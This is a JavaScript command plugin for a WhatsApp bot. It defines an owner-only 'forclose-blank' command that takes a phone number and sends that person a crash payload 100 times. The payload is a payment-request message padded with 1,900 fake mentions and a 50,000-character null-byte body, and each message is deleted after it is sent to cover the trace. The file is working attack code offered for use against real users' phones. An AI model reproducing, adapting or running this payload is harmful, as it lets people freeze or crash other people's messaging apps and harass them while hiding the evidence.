import { createLegacyCommandPlugin } from '../../library/commandPluginRuntime.js';

export const legacySource = `
// ===== DEPS =====
var chalkMod = await import('chalk');
var chalk = chalkMod.default || chalkMod;

// ===== FUNGSI PAYLOAD =====
async function CrashXFreeze(target) {
  try {
    var bugpayment = {
      requestPaymentMessage: {
        currencyCodeIso4217: 'IDR',
        requestFrom: target,
        expiryTimestamp: 0,
        amount: 1
      },
      contextInfo: {
        mentionedJid: Array.from({ length: 1900 }, function() { 
          return '1' + Math.floor(Math.random() * 10000000) + '@s.whatsapp.net'; 
        }),
        remoteJid: target,
        forwarded: true,
        forwardingScore: 9999,
        externalAdReply: {
          title: 'papapipi!',
          body: '\\u0000'.repeat(50000), 
          mimetype: 'image/jpeg',
          caption: '⿻⭑‌⟅ ༑ ▾ SETTOKILL ⿻ MAMPUS⿻ ▾ ༑‌⟆⭑⿻',
          showAdAttribution: false,
          sourceUrl: 't.me/settoganteng',
          thumbnailUrl: 'https://files.catbox.moe/c7wlb0.jpg'
        }
      }
    };
    
    var message = await conn.relayMessage(target, bugpayment, {
      participant: { jid: target },
      quoted: m // Ganti fquoted jadi m
    });
    
    try { console.log(chalk.blue.bold('𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝙁𝙤𝙧𝙘𝙚𝙋𝙖𝙮𝙢𝙚𝙣𝙩 𝙏𝙤 ' + target)); } catch (e) { console.log('Sending ForcePayment To ' + target); }
    
    await conn.sendMessage(target, { delete: message.key });
  } catch (error) {}
}

// ===== ROUTER =====
switch (String(command || '').toLowerCase()) {
case 'forclose-blank': {
  if (!isCreator) {
    await Reply(mess.owner);
    return true;
  }
  
  if (!q) {
    await Reply('— contoh: ' + prefix + command + ' 62');
    return true;
  }
  
  var jidx = String(q).replace(/[^0-9]/g, '');
  if (jidx.startsWith('0')) {
    await Reply('— contoh: ' + prefix + command + ' 62 !!');
    return true;
  }
  
  var target = jidx + '@s.whatsapp.net';
  await Reply('success! send bug to ' + target + '\\n\\nᴛᴏʟᴏɴɢ ᴊᴇᴅᴀ 5ᴍᴇɴɪᴛ sᴇᴛᴇʟᴀʜ ɴɢᴇʙᴜɢ');
  
  for (var i = 0; i < 100; i++) {
    await CrashXFreeze(target);
  }
  
  try { console.log(chalk.red.bold('Success!')); } catch (e) { console.log('Success!'); }
  return true;
}
default:
  return false;
}
`;

export default createLegacyCommandPlugin({
  name: 'command:forcloseblank',
  commands: ['forclose-blank'],
  delegates: [],
  source: legacySource,
  fallbackIfUnmatched: false
});